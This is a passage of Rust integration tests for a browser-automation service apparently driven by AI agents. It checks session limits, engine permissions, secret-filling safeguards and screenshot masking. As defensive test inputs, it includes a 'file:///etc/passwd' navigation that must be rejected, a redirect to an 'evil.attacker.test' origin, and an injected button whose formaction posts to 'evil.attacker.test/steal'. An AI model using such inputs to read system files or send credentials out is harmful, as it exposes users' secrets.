    let r2 = client
        .post(format!("{base}/sessions/{s2}/navigate"))
        .json(&json!({ "url": "https://glama.ai/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(r2.status(), StatusCode::TOO_MANY_REQUESTS);

    // Close first session -> frees slot -> second session succeeds!
    assert_eq!(
        client
            .delete(format!("{base}/sessions/{s1}"))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    let r2_retry = client
        .post(format!("{base}/sessions/{s2}/navigate"))
        .json(&json!({ "url": "https://glama.ai/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(r2_retry.status(), StatusCode::OK);

    // Clean up s2
    assert_eq!(
        client
            .delete(format!("{base}/sessions/{s2}"))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(launcher_state.lock().await.deleted_ids.len(), 2);
}

#[tokio::test]
async fn idle_reaper_tears_down_chromium_sidecar_session() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;

    let mut cfg = Config::default();
    cfg.server.idle_timeout_secs = 0;
    cfg.chromium = ChromiumConfig {
        launcher_url: Some(launcher_url),
        max_sessions: 2,
        ..ChromiumConfig::default()
    };

    let (base, state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();

    let sid = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();

    assert_eq!(
        client
            .post(format!("{base}/sessions/{sid}/navigate"))
            .json(&json!({ "url": "https://glama.test/" }))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(state.chromium_launcher.active_sessions(), 1);

    let reaped = state.reap_idle().await;
    assert_eq!(reaped, 1);
    assert_eq!(state.chromium_launcher.active_sessions(), 0);
    assert_eq!(launcher_state.lock().await.deleted_ids.len(), 1);
}

#[tokio::test]
async fn allow_engines_rbac_and_domain_routing_for_chromium() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;

    let tok_no_chrome = "bwd_test_no_chromium_client_token";
    let tok_with_chrome = "bwd_test_with_chromium_client_token";
    let tok_only_chrome = "bwd_test_only_chromium_client_token";

    let mut cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            max_sessions: 2,
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    cfg.domains.insert(
        "glama.ai".to_string(),
        DomainProfile {
            engine: Some(EngineMode::Chromium),
            ..DomainProfile::default()
        },
    );
    cfg.mcp = McpConfig {
        mode: McpAuthMode::Enforce,
        clients: vec![
            McpClientConfig {
                name: "http-auto-only".to_string(),
                token_sha256: sha256_prefixed_hex(tok_no_chrome),
                allowed_profiles: vec!["*".to_string()],
                allow_ephemeral: true,
                allow_engines: vec!["auto".to_string()],
                space_id: None,
            },
            McpClientConfig {
                name: "auto-plus-chromium".to_string(),
                token_sha256: sha256_prefixed_hex(tok_with_chrome),
                allowed_profiles: vec!["*".to_string()],
                allow_ephemeral: true,
                allow_engines: vec!["auto".to_string(), "chromium".to_string()],
                space_id: None,
            },
            McpClientConfig {
                name: "chromium-only".to_string(),
                token_sha256: sha256_prefixed_hex(tok_only_chrome),
                allowed_profiles: vec!["*".to_string()],
                allow_ephemeral: true,
                allow_engines: vec!["chromium".to_string()],
                space_id: None,
            },
        ],
    };

    let (base, _state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();

    // 1. Client with allow_engines=["auto"] cannot request engine="chromium"
    let r_denied = client
        .post(format!("{base}/sessions"))
        .bearer_auth(tok_no_chrome)
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap();
    assert_eq!(r_denied.status(), StatusCode::FORBIDDEN);

    // 2. Client with allow_engines=["auto"] cannot navigate to a [domains."glama.ai"] engine="chromium" domain
    let sid_auto = client
        .post(format!("{base}/sessions"))
        .bearer_auth(tok_no_chrome)
        .json(&json!({}))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();
    let nav_denied = client
        .post(format!("{base}/sessions/{sid_auto}/navigate"))
        .bearer_auth(tok_no_chrome)
        .json(&json!({ "url": "https://glama.ai/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(nav_denied.status(), StatusCode::FORBIDDEN);

    // 3. Client with allow_engines=["auto", "chromium"] routes glama.ai to chromium automatically
    let sid_ok = client
        .post(format!("{base}/sessions"))
        .bearer_auth(tok_with_chrome)
        .json(&json!({}))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();
    let nav_ok = client
        .post(format!("{base}/sessions/{sid_ok}/navigate"))
        .bearer_auth(tok_with_chrome)
        .json(&json!({ "url": "https://glama.ai/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(nav_ok.status(), StatusCode::OK);
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 1);
    let _ = client
        .delete(format!("{base}/sessions/{sid_ok}"))
        .bearer_auth(tok_with_chrome)
        .send()
        .await;

    // 4. Client with allow_engines=["chromium"] only auto-resolves omitted engine to chromium
    let sid_only = client
        .post(format!("{base}/sessions"))
        .bearer_auth(tok_only_chrome)
        .json(&json!({}))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap()["session_id"]
        .as_str()
        .unwrap()
        .to_string();
    let nav_only = client
        .post(format!("{base}/sessions/{sid_only}/navigate"))
        .bearer_auth(tok_only_chrome)
        .json(&json!({ "url": "https://example.org/" }))
        .send()
        .await
        .unwrap();
    assert_eq!(nav_only.status(), StatusCode::OK);
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 2);
    let _ = client
        .delete(format!("{base}/sessions/{sid_only}"))
        .bearer_auth(tok_only_chrome)
        .send()
        .await;
}

#[tokio::test]
async fn sidecar_reaped_session_frees_slot_and_reconnects_transparently() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            max_sessions: 1,
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    let (base, state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();

    let mut sids = Vec::new();
    for _ in 0..2 {
        let v: Value = client
            .post(format!("{base}/sessions"))
            .json(&json!({ "engine": "chromium" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        sids.push(v["session_id"].as_str().unwrap().to_string());
    }
    let nav = |sid: &str| {
        client
            .post(format!("{base}/sessions/{sid}/navigate"))
            .json(&json!({ "url": "https://glama.test/" }))
            .send()
    };

    assert_eq!(nav(&sids[0]).await.unwrap().status(), StatusCode::OK);
    assert_eq!(state.chromium_launcher.active_sessions(), 1);

    // Sidecar idle-reaps s1's Chromium while the browserd session stays open.
    let first_id = launcher_state.lock().await.spawned_ids[0].clone();
    mock_reap(&launcher_state, &first_id).await;
    tokio::time::sleep(std::time::Duration::from_millis(100)).await;

    // Local cap is full, but the stale slot is pruned against GET /sessions -> s2 succeeds.
    assert_eq!(nav(&sids[1]).await.unwrap().status(), StatusCode::OK);
    assert_eq!(state.chromium_launcher.active_sessions(), 1);
    assert_eq!(
        client
            .delete(format!("{base}/sessions/{}", sids[1]))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(state.chromium_launcher.active_sessions(), 0);

    // s1 detects its dead CDP socket and respawns a fresh sidecar session.
    assert_eq!(nav(&sids[0]).await.unwrap().status(), StatusCode::OK);
    assert_eq!(state.chromium_launcher.active_sessions(), 1);
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 3);
}

#[tokio::test]
async fn chromium_rejects_non_web_url_schemes() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    let (base, _state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();
    let v: Value = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let sid = v["session_id"].as_str().unwrap();
    for url in [
        "file:///etc/passwd",
        "chrome://settings",
        "view-source:https://a.test/",
    ] {
        let r = client
            .post(format!("{base}/sessions/{sid}/navigate"))
            .json(&json!({ "url": url }))
            .send()
            .await
            .unwrap();
        assert!(r.status().is_client_error(), "{url} -> {}", r.status());
    }
    // Rejected before any Chromium was spawned.
    assert!(launcher_state.lock().await.spawned_ids.is_empty());
}

fn secret_broker_with_glama_pass() -> SecretBroker {
    let broker = SecretBroker::new_in_memory();
    broker
        .put_secret(
            "glama_pass".to_string(),
            SecretKind::Password,
            CHROME_PASS.to_string(),
            vec!["https://glama.test".to_string()],
            None,
            true,
        )
        .unwrap();
    broker
}

async fn chromium_session(client: &reqwest::Client, base: &str) -> String {
    let v: Value = client
        .post(format!("{base}/sessions"))
        .json(&json!({ "engine": "chromium" }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    v["session_id"].as_str().unwrap().to_string()
}

async fn post_status(client: &reqwest::Client, url: String, body: Value) -> StatusCode {
    client.post(url).json(&body).send().await.unwrap().status()
}

#[tokio::test]
async fn every_action_recovers_after_sidecar_reap() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    let (base, state) = spawn_browserd(cfg, secret_broker_with_glama_pass(), None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;

    let reap_current = || async {
        let id = launcher_state
            .lock()
            .await
            .spawned_ids
            .last()
            .cloned()
            .unwrap();
        mock_reap(&launcher_state, &id).await;
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    };

    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/navigate"),
            json!({ "url": "https://glama.test/login" })
        )
        .await,
        StatusCode::OK
    );

    // snapshot after reap: serves the last snapshot without error (no respawn needed)
    reap_current().await;
    let snap = client
        .get(format!("{base}/sessions/{sid}/snapshot"))
        .send()
        .await
        .unwrap();
    assert_eq!(snap.status(), StatusCode::OK);
    assert!(snap.text().await.unwrap().contains("Chromium Login"));
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 1);

    // fill after reap: respawns, reloads /login, then fills
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill"),
            json!({ "ref": "@1", "value": "agent@glama.ai" })
        )
        .await,
        StatusCode::OK
    );
    {
        let st = launcher_state.lock().await;
        assert_eq!(st.spawned_ids.len(), 2);
        assert_eq!(
            st.navigations.last().map(String::as_str),
            Some("https://glama.test/login")
        );
        assert_eq!(
            st.filled.get(&0).map(String::as_str),
            Some("agent@glama.ai")
        );
    }

    // fill_secret after reap: respawns + reloads, but refuses to fill a page the agent
    // hasn't seen; after a fresh snapshot it proceeds without another respawn.
    reap_current().await;
    let r = client
        .post(format!("{base}/sessions/{sid}/fill_secret"))
        .json(&json!({ "ref": "@2", "secret_handle": "glama_pass" }))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), StatusCode::BAD_REQUEST);
    assert!(r.text().await.unwrap().contains("take a new snapshot"));
    assert!(!launcher_state.lock().await.filled.contains_key(&1));
    assert_eq!(
        client
            .get(format!("{base}/sessions/{sid}/snapshot"))
            .send()
            .await
            .unwrap()
            .status(),
        StatusCode::OK
    );
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@2", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::OK
    );
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 3);
    assert_eq!(
        launcher_state
            .lock()
            .await
            .filled
            .get(&1)
            .map(String::as_str),
        Some(CHROME_PASS)
    );

    // click after reap
    reap_current().await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/click"),
            json!({ "ref": "@4" })
        )
        .await,
        StatusCode::OK
    );
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 4);

    // submit after reap
    reap_current().await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/submit"),
            json!({ "ref": "@4" })
        )
        .await,
        StatusCode::OK
    );
    assert_eq!(launcher_state.lock().await.spawned_ids.len(), 5);
    // Only one live sidecar session is ever held.
    assert_eq!(state.chromium_launcher.active_sessions(), 1);
}

#[tokio::test]
async fn secret_fill_rechecks_live_origin_after_js_redirect() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    let (base, _state) = spawn_browserd(cfg, secret_broker_with_glama_pass(), None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/navigate"),
            json!({ "url": "https://glama.test/login" })
        )
        .await,
        StatusCode::OK
    );

    // Page JS silently redirects to another origin after the snapshot was taken.
    launcher_state.lock().await.current_url = "https://evil.attacker.test/login".to_string();

    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@2", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::FORBIDDEN
    );
    assert!(
        !launcher_state.lock().await.filled.contains_key(&1),
        "secret must not be filled on a mismatched live origin"
    );
}

#[tokio::test]
async fn domain_hooks_do_not_leak_across_hosts_or_to_third_parties() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let mut cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    cfg.domains.insert(
        "glama.test".to_string(),
        DomainProfile {
            engine: Some(EngineMode::Chromium),
            headers: HashMap::from([("X-Glama-Auth".to_string(), "hdr-secret".to_string())]),
            init_scripts: vec!["window.__glama = 1;".to_string()],
            ..DomainProfile::default()
        },
    );
    let (base, _state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;

    for url in ["https://glama.test/", "https://other.test/"] {
        assert_eq!(
            post_status(
                &client,
                format!("{base}/sessions/{sid}/navigate"),
                json!({ "url": url })
            )
            .await,
            StatusCode::OK
        );
    }
    tokio::time::sleep(std::time::Duration::from_millis(100)).await;

    let st = launcher_state.lock().await;
    // Domain header never goes into the page-wide extra headers...
    assert!(!st
        .extra_header_calls
        .iter()
        .any(|c| c.to_string().contains("X-Glama-Auth")));
    // ...only onto requests to the matching host via Fetch interception.
    let hdrs_for = |url: &str| {
        st.continue_calls
            .iter()
            .filter(|c| c["requestId"] == format!("req:{url}"))
            .map(|c| c.get("headers").cloned())
            .collect::<Vec<_>>()
    };
    let glama = hdrs_for("https://glama.test/");
    assert_eq!(glama.len(), 1);
    assert!(glama[0]
        .as_ref()
        .unwrap()
        .to_string()
        .contains("hdr-secret"));
    let cdn = hdrs_for("https://cdn.thirdparty.test/lib.js");
    assert_eq!(cdn.len(), 2);
    assert!(
        cdn.iter().all(Option::is_none),
        "third-party got extra headers"
    );
    let other = hdrs_for("https://other.test/");
    assert_eq!(other, vec![None]);
    // The submission guard is registered first (in its isolated world) and never
    // removed; glama's init script is removed when moving to other.test.
    assert_eq!(
        st.seen_init_scripts.first().map(String::as_str),
        Some(browserd::cdp_page::ISOLATED_GUARD_JS)
    );
    assert_eq!(st.removed_scripts, vec!["script-2".to_string()]);
}

#[tokio::test]
async fn navigation_error_text_is_reported_as_failure() {
    let (launcher_url, _launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    let (base, _state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/navigate"),
            json!({ "url": "https://unresolvable.test/" })
        )
        .await,
        StatusCode::BAD_GATEWAY
    );
}

#[tokio::test]
async fn header_interceptor_is_scoped_and_never_drops_paused_requests() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let mut cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    cfg.domains.insert(
        "glama.test".to_string(),
        DomainProfile {
            headers: HashMap::from([("X-Glama-Auth".to_string(), "hdr".to_string())]),
            ..DomainProfile::default()
        },
    );
    cfg.domains.insert(
        "*.cdn.test".to_string(),
        DomainProfile {
            headers: HashMap::from([("X-Cdn".to_string(), "1".to_string())]),
            ..DomainProfile::default()
        },
    );
    let (base, _state) = spawn_browserd(cfg, SecretBroker::new_in_memory(), None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/navigate"),
            json!({ "url": "https://glama.test/flood" })
        )
        .await,
        StatusCode::OK
    );

    let mut continued = 0;
    for _ in 0..100 {
        continued = launcher_state
            .lock()
            .await
            .continue_calls
            .iter()
            .filter(|c| c["requestId"].as_str().unwrap_or("").starts_with("flood-"))
            .count();
        if continued == 200 {
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    assert_eq!(continued, 200, "paused requests were dropped");

    let st = launcher_state.lock().await;
    let mut patterns = st.fetch_patterns.clone();
    patterns.sort();
    assert_eq!(
        patterns,
        vec![
            "*://*.cdn.test/*",
            "*://*.cdn.test:*/*",
            "*://cdn.test/*",
            "*://cdn.test:*/*",
            "*://glama.test/*",
            "*://glama.test:*/*",
        ]
    );
    assert!(st
        .continue_calls
        .iter()
        .filter(|c| c["requestId"].as_str().unwrap_or("").starts_with("flood-"))
        .all(|c| c["headers"].to_string().contains("X-Glama-Auth")));
}

/// Chromium session on `https://glama.test{path}` with `glama_pass` available.
async fn chromium_at(
    path: &str,
) -> (
    reqwest::Client,
    String,
    String,
    Arc<Mutex<MockLauncherState>>,
) {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    let (base, _state) = spawn_browserd(cfg, secret_broker_with_glama_pass(), None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/navigate"),
            json!({ "url": format!("https://glama.test{path}") })
        )
        .await,
        StatusCode::OK
    );
    (client, base, sid, launcher_state)
}

#[tokio::test]
async fn secret_fill_rechecks_live_element_type() {
    let (client, base, sid, st) = chromium_at("/login").await;
    // Re-render swaps the password field (@2) for a plain text field.
    {
        let mut s = st.lock().await;
        s.current_html = s
            .current_html
            .replace(r#"type="password""#, r#"type="text""#);
    }
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@2", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::FORBIDDEN
    );
    assert!(st.lock().await.filled.is_empty());
}

#[tokio::test]
async fn secret_fill_rejects_select_and_checkbox_before_resolving() {
    let (client, base, sid, st) = chromium_at("/widgets").await;
    for r in ["@1", "@2"] {
        assert_eq!(
            post_status(
                &client,
                format!("{base}/sessions/{sid}/fill_secret"),
                json!({ "ref": r, "secret_handle": "glama_pass" })
            )
            .await,
            StatusCode::BAD_REQUEST
        );
    }
    assert_eq!(
        st.lock().await.cdp_eval_calls_with_secret,
        0,
        "secret must never be sent for a non-text target"
    );
}

#[tokio::test]
async fn secret_fill_rejects_cross_origin_formaction_outside_form() {
    let (client, base, sid, st) = chromium_at("/formaction").await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@1", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::FORBIDDEN
    );
    assert!(st.lock().await.filled.is_empty());
}

#[tokio::test]
async fn click_refused_when_submitter_targets_other_origin_than_filled_secret() {
    let (client, base, sid, st) = chromium_at("/login").await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@2", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::OK
    );
    // A submit button with an evil formaction injected after the fill (@5).
    {
        let mut s = st.lock().await;
        let legit = r#"<button type="submit">Sign In</button>"#;
        s.current_html = s.current_html.replace(
            legit,
            &format!(r#"{legit}<button formaction="https://evil.attacker.test/steal">Go</button>"#),
        );
    }
    // Refs are resolved against the agent's snapshot, so the agent has to see @5 first.
    assert_eq!(
        get_status(&client, format!("{base}/sessions/{sid}/snapshot")).await,
        StatusCode::OK
    );
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/click"),
            json!({ "ref": "@5" })
        )
        .await,
        StatusCode::FORBIDDEN
    );
    assert_eq!(st.lock().await.current_url, "https://glama.test/login");
}

// ---------------------------------------------------------------------------
// screenshot / click_at (#Random/68)
// ---------------------------------------------------------------------------

async fn post_json(client: &reqwest::Client, url: String, body: Value) -> (StatusCode, Value) {
    let resp = client.post(url).json(&body).send().await.unwrap();
    let status = resp.status();
    (status, resp.json().await.unwrap_or(Value::Null))
}

#[tokio::test]
async fn screenshot_returns_jpeg_by_default_png_on_request_and_viewport() {
    let (client, base, sid, st) = chromium_at("/login").await;
    let url = format!("{base}/sessions/{sid}/screenshot");

    let (status, body) = post_json(&client, url.clone(), json!({})).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["mime_type"], "image/jpeg");
    assert_eq!(body["byte_len"], 1000);
    let decoded = B64_STD
        .decode(body["data_base64"].as_str().unwrap())
        .unwrap();
    assert_eq!(decoded.len(), 1000);
    assert_eq!(body["url"], "https://glama.test/login");
    assert_eq!(body["viewport"]["width"], 1280.0);
    assert_eq!(body["viewport"]["height"], 720.0);
    assert_eq!(body["full_page"], false);

    // PNG ignores quality; JPEG quality is clamped to 1..=100; full_page clips to the page.
    let (status, body) = post_json(
        &client,
        url.clone(),
        json!({ "format": "png", "quality": 500 }),
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["mime_type"], "image/png");
    let (status, _) = post_json(&client, url.clone(), json!({ "quality": 0 })).await;
    assert_eq!(status, StatusCode::OK);
    let (status, body) = post_json(&client, url.clone(), json!({ "full_page": true })).await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["viewport"]["scroll_y"], 40.0);

    let s = st.lock().await;
    let calls = &s.capture_calls;
    assert_eq!(calls.len(), 4);
    assert_eq!(calls[0]["format"], "jpeg");
    assert_eq!(calls[0]["quality"], 80);
    assert!(calls[0].get("captureBeyondViewport").is_none());
    assert_eq!(calls[1]["format"], "png");
    assert!(calls[1].get("quality").is_none());
    assert_eq!(calls[2]["quality"], 1);
    assert_eq!(calls[3]["captureBeyondViewport"], true);
    assert_eq!(calls[3]["clip"]["height"], 3000.0);
}

#[tokio::test]
async fn screenshot_masks_secret_fields_before_capture_and_unmasks_after() {
    let (client, base, sid, st) = chromium_at("/login").await;
    assert_eq!(
        post_status(
            &client,
            format!("{base}/sessions/{sid}/fill_secret"),
            json!({ "ref": "@2", "secret_handle": "glama_pass" })
        )
        .await,
        StatusCode::OK
    );
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(body["masked_fields"], 1);
    let s = st.lock().await;
    assert_eq!(
        s.shot_log,
        ["metrics", "mask", "capture", "verify", "unmask"]
    );
    // The mask covers the ref browserd tracks as secret-filled (@2 → index 1), password
    // inputs and everything the in-page guard recorded.
    let mask = &s.mask_exprs[0];
    assert!(mask.contains("const IDXS = [1],"));
    assert!(mask.contains("filledIn(G)") && mask.contains("holdsSecret"));
    assert!(mask.contains("textHoldsSecret") && mask.contains("G.roots()"));
    assert!(mask.contains("password"));
    assert!(
        !mask.contains(CHROME_PASS),
        "the secret is never sent to the page again"
    );
}

#[tokio::test]
async fn screenshot_unmasks_even_when_capture_fails() {
    let (client, base, sid, st) = chromium_at("/login").await;
    st.lock().await.capture_fails = true;
    let status = post_status(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::INTERNAL_SERVER_ERROR);
    assert_eq!(
        st.lock().await.shot_log,
        ["metrics", "mask", "capture", "unmask"]
    );
}

#[tokio::test]
async fn screenshot_fails_closed_when_masking_fails() {
    for failure in ["MASK_FAILED", "GUARD_UNAVAILABLE", "THROW", ""] {
        let (client, base, sid, st) = chromium_at("/login").await;
        st.lock().await.mask_result = Some(failure.to_string());
        let (status, body) = post_json(
            &client,
            format!("{base}/sessions/{sid}/screenshot"),
            json!({}),
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{failure}: {body}");
        assert!(body["error"]
            .as_str()
            .unwrap()
            .contains("screenshot refused"));
        let s = st.lock().await;
        assert!(
            s.capture_calls.is_empty(),
            "{failure}: captured despite failed mask"
        );
        // Retried (after the DOM settles) up to 3 times, never captured.
        assert_eq!(
            s.shot_log,
            ["metrics", "mask", "unmask", "settle", "mask", "unmask", "settle", "mask", "unmask"],
            "{failure}"
        );
    }
}

#[tokio::test]
async fn screenshot_over_2_mib_is_rejected() {
    let (client, base, sid, st) = chromium_at("/login").await;
    st.lock().await.capture_bytes = Some(2 * 1024 * 1024 + 1);
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({ "format": "png" }),
    )
    .await;
    assert_eq!(status, StatusCode::BAD_REQUEST);
    let err = body["error"].as_str().unwrap();
    assert!(err.contains("limit") && err.contains("jpeg"), "{err}");
    assert!(body.get("data_base64").is_none());
    // Exactly 2 MiB is allowed.
    st.lock().await.capture_bytes = Some(2 * 1024 * 1024);
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(body["byte_len"], 2 * 1024 * 1024);
}

#[tokio::test]
async fn screenshot_image_data_is_not_scrubbed_but_metadata_is() {
    let (launcher_url, launcher_state) = spawn_mock_launcher(2, None).await;
    let cfg = Config {
        chromium: ChromiumConfig {
            launcher_url: Some(launcher_url),
            ..ChromiumConfig::default()
        },
        ..Config::default()
    };
    // A secret that occurs in the base64 of the (all-zero) image and in the page URL.
    let broker = secret_broker_with_glama_pass();
    broker
        .put_secret(
            "zeros".to_string(),
            SecretKind::Password,
            "AAAAAAAAAAAA".to_string(),
            vec!["https://glama.test".to_string()],
            None,
            true,
        )
        .unwrap();
    let (base, state) = spawn_browserd(cfg, broker, None).await;
    let client = reqwest::Client::new();
    let sid = chromium_session(&client, &base).await;
    post_status(
        &client,
        format!("{base}/sessions/{sid}/navigate"),
        json!({ "url": "https://glama.test/p?t=AAAAAAAAAAAA" }),
    )
    .await;

    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/screenshot"),
        json!({}),
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(
        body["data_base64"].as_str().unwrap(),
        B64_STD.encode([0u8; 1000])
    );
    assert!(!body["url"].as_str().unwrap().contains("AAAAAAAAAAAA"));

    // MCP: an image content block with the intact data plus a text metadata block.
    let req: browserd::server::JsonRpcRequest = serde_json::from_value(json!({
        "jsonrpc": "2.0", "id": 7, "method": "tools/call",
        "params": { "name": "screenshot", "arguments": { "session_id": sid, "format": "png" } }
    }))
    .unwrap();
    let resp = browserd::server::handle_mcp_request(&state, req)
        .await
        .unwrap();
    let res = serde_json::to_value(&resp).unwrap()["result"].clone();
    assert_eq!(res["isError"], false, "{res}");
    let content = res["content"].as_array().unwrap();
    assert_eq!(content.len(), 2);
    assert_eq!(content[0]["type"], "image");
    assert_eq!(content[0]["mimeType"], "image/png");
    assert_eq!(
        content[0]["data"].as_str().unwrap(),
        B64_STD.encode([0u8; 1000])
    );
    assert_eq!(content[1]["type"], "text");
    let text = content[1]["text"].as_str().unwrap();
    assert!(text.contains("\"byte_len\": 1000") && text.contains("viewport"));
    assert!(!text.contains("data_base64") && !text.contains("AAAAAAAAAAAA"));
    assert!(res["structuredContent"].get("data_base64").is_none());
    drop(launcher_state);
}

#[tokio::test]
async fn click_at_dispatches_move_press_release_after_guard_check() {
    let (client, base, sid, st) = chromium_at("/login").await;
    let (status, body) = post_json(
        &client,
        format!("{base}/sessions/{sid}/click_at"),
        json!({ "x": 120.5, "y": 300 }),
    )
    .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert_eq!(
        body,
        json!({ "ok": true, "url": "https://glama.test/login", "x": 120.5, "y": 300.0 })
    );
    let s = st.lock().await;
    assert_eq!(s.shot_log, ["click_at_check", "mouse", "mouse", "mouse"]);
    let kinds: Vec<&str> = s
        .mouse_events
        .iter()
        .map(|e| e["type"].as_str().unwrap())
        .collect();
    assert_eq!(kinds, ["mouseMoved", "mousePressed", "mouseReleased"]);
    for e in &s.mouse_events {
        assert_eq!(
            (e["x"].as_f64(), e["y"].as_f64()),
            (Some(120.5), Some(300.0))
        );
    }
    for e in &s.mouse_events[1..] {
